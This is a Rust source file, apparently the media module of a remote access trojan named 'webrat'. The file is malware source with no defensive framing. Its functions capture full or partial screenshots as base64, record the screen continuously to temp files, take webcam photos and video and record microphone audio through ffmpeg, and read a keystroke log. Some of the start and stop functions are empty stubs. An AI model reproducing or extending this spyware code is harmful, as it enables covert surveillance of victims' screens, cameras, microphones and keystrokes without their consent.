// src/modules/media.rs
use crate::utils::b64;
use serde_json::{json, Value};
use screenshots::Screen;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;

pub fn screenshot() -> Value {
    let screens = Screen::all().unwrap_or_default();
    let screen = match screens.first() { Some(s) => s, None => return json!({"error": "no screen"}) };
    match screen.capture() {
        Ok(img) => {
            let mut buf = std::io::Cursor::new(Vec::new());
            if img.write_to(&mut buf, image::ImageFormat::Png).is_ok() {
                let data = buf.into_inner();
                json!({"data": b64(&data), "size": data.len()})
            } else { json!({"error": "encode failed"}) }
        }
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn screenshot_region(args: Value) -> Value {
    let x = args.get("x").and_then(|v| v.as_i64()).unwrap_or(0) as i32;
    let y = args.get("y").and_then(|v| v.as_i64()).unwrap_or(0) as i32;
    let w = args.get("w").and_then(|v| v.as_i64()).unwrap_or(100) as u32;
    let h = args.get("h").and_then(|v| v.as_i64()).unwrap_or(100) as u32;
    let screens = Screen::all().unwrap_or_default();
    let screen = match screens.first() { Some(s) => s, None => return json!({"error": "no screen"}) };
    match screen.capture_area(x, y, w, h) {
        Ok(img) => {
            let mut buf = std::io::Cursor::new(Vec::new());
            if img.write_to(&mut buf, image::ImageFormat::Png).is_ok() {
                let data = buf.into_inner();
                json!({"data": b64(&data), "size": data.len()})
            } else { json!({"error": "encode failed"}) }
        }
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn screen_record_start(_args: Value) -> Value {
    let stop = Arc::new(AtomicBool::new(false));
    let s = stop.clone();
    std::thread::spawn(move || {
        while !s.load(Ordering::Relaxed) {
            if let Some(screen) = Screen::all().unwrap_or_default().first() {
                if let Ok(img) = screen.capture() {
                    let mut buf = std::io::Cursor::new(Vec::new());
                    let _ = img.write_to(&mut buf, image::ImageFormat::Png);
                    let p = std::env::temp_dir().join(format!("webrat_rec_{}.png", crate::utils::now()));
                    let _ = std::fs::write(&p, buf.into_inner());
                }
            }
            std::thread::sleep(std::time::Duration::from_secs(1));
        }
    });
    json!({"ok": true})
}

pub fn screen_record_stop() -> Value { json!({"ok": true}) }

pub fn webcam_photo() -> Value {
    let tmp = std::env::temp_dir().join("webrat_cam.jpg");
    let out = std::process::Command::new("ffmpeg")
        .args(["-f", "dshow", "-i", "video=Integrated Camera", "-frames:v", "1", "-y", tmp.to_str().unwrap_or("cam.jpg")])
        .output();
    match out {
        Ok(o) if o.status.success() => match std::fs::read(&tmp) {
            Ok(data) => { let _ = std::fs::remove_file(&tmp); json!({"data": b64(&data), "size": data.len()}) }
            Err(e) => json!({"error": e.to_string()}),
        },
        Ok(o) => json!({"error": String::from_utf8_lossy(&o.stderr)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn webcam_video_start(_args: Value) -> Value {
    std::thread::spawn(|| {
        let _ = std::process::Command::new("ffmpeg")
            .args(["-f", "dshow", "-i", "video=Integrated Camera", "-t", "60", "-y",
                   &std::env::temp_dir().join("webrat_cam.mp4").to_string_lossy()])
            .output();
    });
    json!({"ok": true})
}

pub fn webcam_video_stop() -> Value { json!({"ok": true}) }

pub fn audio_record_start(_args: Value) -> Value {
    std::thread::spawn(|| {
        let _ = std::process::Command::new("ffmpeg")
            .args(["-f", "dshow", "-i", "audio=Microphone", "-t", "60", "-y",
                   &std::env::temp_dir().join("webrat_audio.wav").to_string_lossy()])
            .output();
    });
    json!({"ok": true})
}

pub fn audio_record_stop() -> Value { json!({"ok": true}) }

pub fn keylog_start() -> Value { json!({"ok": true}) }
pub fn keylog_stop() -> Value { json!({"ok": true}) }

pub fn keylog_read() -> Value {
    let p = std::env::temp_dir().join("webrat_kl.log");
    match std::fs::read_to_string(&p) {
        Ok(s) => json!({"log": s}),
        Err(_) => json!({"log": ""}),
    }
}
